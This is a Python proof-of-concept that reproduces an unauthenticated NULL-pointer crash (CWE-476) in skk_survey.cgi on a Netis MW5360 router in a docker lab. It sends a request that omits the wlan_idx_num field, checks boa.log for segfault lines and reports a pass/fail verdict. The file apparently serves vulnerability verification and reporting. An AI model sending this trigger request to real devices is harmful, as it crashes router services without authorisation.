#!/usr/bin/env python3
"""VULN-mw5360-40-nullderef-skksurvey - Netis MW5360 V1.0.1.7563 skk_survey.cgi NULL-pointer deref (CWE-476).

`/cgi-bin/skk_survey.cgi` is dispatched to handler `skk_survey` (0x419920) with flags == 2 in
IGD_CGI_FUN_MAP, i.e. reachable before any login check.

Static data flow (netis.cgi.mips, MIPS32-LE):

    00419958  lw  $a0, 0xfc($fp)            ; params list
    00419960  a1 = "wlan_idx_num"           ; 0x4284d0
    00419964  jal get_form_value            ; -> $v0 = NULL when the field is absent
    0041996c  sw  $v0, 0x4c($fp)
    00419970  lw  $a0, 0x4c($fp)            ; a0 = NULL
    00419974  jal atoi                      ; atoi(NULL) -> SIGSEGV

get_form_value (0x407728) returns a NULL pointer when the named field is missing from the
request; skk_survey passes that pointer to atoi() without checking.  The binary's own SIGSEGV
handler (segv_handler, 0x4071d0) writes one line to /var/log/boa.log:

    ./skk_survey.cgi(segv_handler+0x40)[0x4071d0]

and the CGI child dies mid-request (HTTP 200, empty body).  boa itself stays up.

When the field IS present, atoi() succeeds: the handler builds "wlan%d", calls
getSiteSurvey() and in this lab (no radio) the ioctl loop takes ~16 s and returns -1, so the
request also ends as HTTP 200 with an empty body but does NOT crash.  The control therefore
distinguishes itself by (a) elapsed time (~16 s vs ~0.1 s) and (b) no segv_handler line.

Checks (all must hold for PASS):
  1. baseline: /var/log/boa.log carries no segv_handler line;
  2. unauthenticated context: skk_get.cgi?app=routerState reports login_flag=0 (no Cookie sent);
  3. control: GET skk_survey.cgi?wlan_idx_num=0 -> HTTP 200, no new segv line (ioctl loop,
     ~16 s);
  4. trigger: GET /cgi-bin/skk_survey.cgi (no wlan_idx_num field) -> HTTP 200 empty body and
     boa.log gains exactly one `./skk_survey.cgi(segv_handler+0x40)[0x4071d0]` line;
  5. after: /login.html still answers 200 (boa alive; only the CGI child died).

The boa.log observation is done through `docker exec` in the lab container (the image only
publishes 80/tcp); that helper is lab-specific and documented in the report.

Usage:
    python3 poc/vuln-mw5360-40-nullderef-skksurvey.py --target http://127.0.0.1:56464
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-40-nullderef-skksurvey.py --target 127.0.0.1 --port 56464
"""
import argparse
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
TARGET_CGI = "/cgi-bin/skk_survey.cgi"
CONTROL_QUERY = "/cgi-bin/skk_survey.cgi?wlan_idx_num=0"
SEGV_MARK = "segv_handler"

# The control path runs the radio-less ioctl loop (~16 s).  Give it room, but bound it.
CONTROL_TIMEOUT = 45


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, errors="replace", timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def segv_lines(container):
    rc, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return [l.strip() for l in out.splitlines() if SEGV_MARK in l]


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    print("target=%s nonce=%s" % (base, nonce() or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # --- 1. baseline: no segv_handler line in boa.log -------------------------
    before = segv_lines(container)
    checks.add("baseline: boa.log has no segv_handler line", len(before) == 0,
               "segv_lines=%d" % len(before))

    # --- 2. unauthenticated context ------------------------------------------
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # --- 3. control: wlan_idx_num present -> normal path, no crash -----------
    t0 = time.time()
    st_c, body_c = http_request(base + CONTROL_QUERY, timeout=CONTROL_TIMEOUT)
    ctl_secs = time.time() - t0
    after_c = segv_lines(container)
    checks.add("control: GET skk_survey.cgi?wlan_idx_num=0 -> HTTP 200, no segv, no crash",
               st_c == 200 and len(after_c) == 0,
               "HTTP %d body=%r segv_lines=%d elapsed=%.1fs" % (st_c, body_c.strip()[:40], len(after_c), ctl_secs))

    # --- 4. trigger: skk_survey.cgi without the wlan_idx_num field -----------
    t0 = time.time()
    st_t, body_t = http_request(base + TARGET_CGI, timeout=15)
    trig_secs = time.time() - t0
    after = segv_lines(container)
    new = after[len(after_c):]
    hits = [l for l in new if "skk_survey.cgi" in l]
    print("trigger GET %s -> HTTP %d body=%r new_segv=%r elapsed=%.2fs" % (TARGET_CGI, st_t, body_t[:40], new, trig_secs))
    checks.add("trigger: GET skk_survey.cgi (no wlan_idx_num field) returns HTTP 200 empty body",
               st_t == 200 and body_t.strip() == "", "HTTP %d body=%r elapsed=%.2fs" % (st_t, body_t[:40], trig_secs))
    checks.add("trigger: boa.log gains one ./skk_survey.cgi(segv_handler+0x40)[0x4071d0] line",
               len(after) == len(after_c) + 1 and len(hits) == 1,
               "segv_lines %d->%d new=%r" % (len(after_c), len(after), new))

    # --- 5. boa itself stays alive -------------------------------------------
    st_a, _ = http_request(base + "/login.html")
    checks.add("after: /login.html still answers 200 (boa alive)", st_a == 200, "HTTP %d" % st_a)

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauthenticated GET /cgi-bin/skk_survey.cgi without the wlan_idx_num field -> HTTP %d empty body "
          "and boa.log gained %r (segv lines %d->%d); control wlan_idx_num=0 -> HTTP %d, no segv, %.1fs "
          "(ioctl loop); login_flag=%s; boa alive after (login.html HTTP %d)"
          % (st_t, hits[0] if hits else None, len(after_c), len(after), st_c, ctl_secs, lf, st_a))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
